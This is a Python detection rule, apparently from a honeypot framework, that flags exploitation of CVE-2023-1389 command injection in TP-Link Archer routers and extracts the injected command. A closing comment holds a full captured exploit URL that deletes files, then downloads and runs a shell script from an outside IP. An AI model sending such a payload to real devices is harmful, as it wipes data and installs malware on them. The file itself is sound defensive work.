import re
from request import Request
from urllib.parse import unquote
from detection.rules.rule import Rule
from detection.report import Report, Veredict


class Cve_2023_1389(Rule):

    title = "CVE-2023-1389"
    exploit_ref = "CVE-2023-1389"
    description = "CVE-2023-1389 remote command execution in TP-Link Archer devices"
    port = 80
    https = False
    banner = None

    def parse_request(self, request: Request) -> Report:

        report = Report()
        if request.request_type != 'GET':
            return

        # Exploit
        if not request.path.startswith('/cgi-bin/luci/;stok=/locale'):
            return

        report.veredict = Veredict.EXPLOITATION

        command_matches = re.findall(r'country=\$\((.*?)\)', request.path)
        print(f'Matches: {command_matches}')
        print(f' r p: {request.path}')
        if command_matches:
            cmd_match = command_matches[0]
            report.command = unquote(cmd_match)

        return report

# /cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(rm%20-rf%20%2A%3B%20cd%20%2Ftmp%3B%20wget%20http%3A%2F%2F185.224.128.191%2Ftenda.sh%3B%20chmod%20777%20tenda.sh%3B.%2Ftenda.sh)",
